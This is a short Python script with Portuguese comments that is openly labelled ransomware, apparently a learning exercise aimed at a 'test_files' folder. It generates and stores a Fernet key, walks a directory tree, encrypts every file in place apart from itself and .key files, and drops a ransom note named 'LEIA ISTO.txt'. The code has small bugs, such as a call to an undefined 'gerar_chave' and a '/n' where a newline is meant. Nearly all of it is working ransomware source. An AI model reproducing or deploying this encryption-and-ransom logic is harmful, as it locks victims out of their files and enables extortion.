from cryptography.fernet import Fernet
import os

#1- Gerar chave de criptografia

def generate_key():
    chave = Fernet.generate_key() 
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

#2- Carregar chave salva

def carregar_chave():
    return open("chave.key", "rb").read()

#3- Criptrografa um arquivo

def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados  = file.read()
    dados_criptografados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_criptografados)

#4- Encontrar aquivos para criptografar

def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista


#5 Mensagem de resgate

def criar_mensagem_resgate():
    with open("LEIA ISTO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados/n")
        f.write("Para descriptografá-los, você precisa da chave de criptografia, blablabla.")

#6 Executar o prograama

def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransomware executado!")

if __name__ == "__main__":
    main()
